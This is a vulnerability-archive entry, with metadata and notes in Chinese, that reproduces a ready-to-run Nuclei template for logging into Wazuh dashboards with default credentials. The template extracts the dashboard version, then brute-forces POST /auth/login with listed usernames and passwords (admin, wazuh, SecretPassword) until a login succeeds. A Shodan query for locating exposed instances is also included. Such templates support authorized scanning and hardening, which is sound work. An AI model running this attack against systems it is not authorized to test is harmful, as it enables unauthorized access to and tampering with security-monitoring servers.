---
title: 'wazuh-default-login: Wazuh - Default Login'
cve: ''
severity: 高危
type: ''
vendor: wazuh
product: Wazuh
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wazuh-default-login.yaml
biupoc_url: https://poc.biu.life/ti/gb2f8gmDsFFTpv68NgLGP0uLcUVtZ2OLw6fgTHo_vPvdn6u3Iuh5U-DJe66ogfgrx_c6u1e5F5DZ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wazuh-default-login.yaml
- https://documentation.wazuh.com/current/user-manual/user-administration/password-management.html
- https://documentation.wazuh.com/current/deployment-options/docker/changing-default-password.html
- https://documentation.wazuh.com/current/cloud-service/getting-started/access-wazuh-wui.html
- https://documentation.wazuh.com/current/installation-guide/wazuh-dashboard/installation-assistant.html
- https://www.reddit.com/r/Wazuh/comments/utfk8l/whats_the_default_login_id_password_for_the/
- https://github.com/projectdiscovery/nuclei-templates/issues/9479
- https://documentation.wazuh.com/current/quickstart.html
- https://groups.google.com/g/wazuh/c/rey2iIS8rr4
- https://stackoverflow.com/questions/65401755/wazuh-how-to-change-admin-password-for-web-interface
---

# wazuh-default-login: Wazuh - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gb2f8gmDsFFTpv68NgLGP0uLcUVtZ2OLw6fgTHo_vPvdn6u3Iuh5U-DJe66ogfgrx_c6u1e5F5DZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wazuh
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wazuh contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: wazuh-default-login

info:
  name: Wazuh - Default Login
  author: theamanrawat,denandz,PulseSecurity.co.nz
  severity: high
  description: |
    Wazuh contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://documentation.wazuh.com/current/user-manual/user-administration/password-management.html
    - https://wazuh.com
    - https://documentation.wazuh.com/current/deployment-options/docker/wazuh-container.html#single-node-deployment
  classification:
    cpe: cpe:2.3:a:wazuh:wazuh:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 7
    vendor: wazuh
    product: wazuh
    shodan-query: "title:\"Wazuh\""
  tags: wazuh,default-login,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/app/login"

    extractors:
      - type: regex
        part: body
        name: osd
        group: 1
        internal: true
        regex:
          - '&quot;version&quot;:&quot;([0-9.]+)&quot;'

  - raw:
      - |
        POST /auth/login HTTP/1.1
        Host: {{Hostname}}
        Osd-Version: {{osd}}
        osd-xsrf: osd-fetch
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: clusterbomb
    payloads:
      username:
        - "admin"
        - "wazuh"
      password:
        - "admin"
        - "wazuh"
        - "SecretPassword"
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"username":'
          - '"roles":'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210083407589987e1ae88ecac1d92da649fa4d0884720c70f8147504769c11ee84bf022100bed1804502ceb5299469135e1b4de35cc0f39abab84f772733cdf2334c4f1b18:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wazuh-default-login-wazuh-default-login.yaml`](../../pocs/2025/2025_wazuh-default-login-wazuh-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wazuh-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wazuh-default-login.yaml
- https://documentation.wazuh.com/current/user-manual/user-administration/password-management.html
- https://documentation.wazuh.com/current/deployment-options/docker/changing-default-password.html
- https://documentation.wazuh.com/current/cloud-service/getting-started/access-wazuh-wui.html
- https://documentation.wazuh.com/current/installation-guide/wazuh-dashboard/installation-assistant.html
- https://www.reddit.com/r/Wazuh/comments/utfk8l/whats_the_default_login_id_password_for_the/
- https://github.com/projectdiscovery/nuclei-templates/issues/9479
- https://documentation.wazuh.com/current/quickstart.html
- https://groups.google.com/g/wazuh/c/rey2iIS8rr4
- https://stackoverflow.com/questions/65401755/wazuh-how-to-change-admin-password-for-web-interface
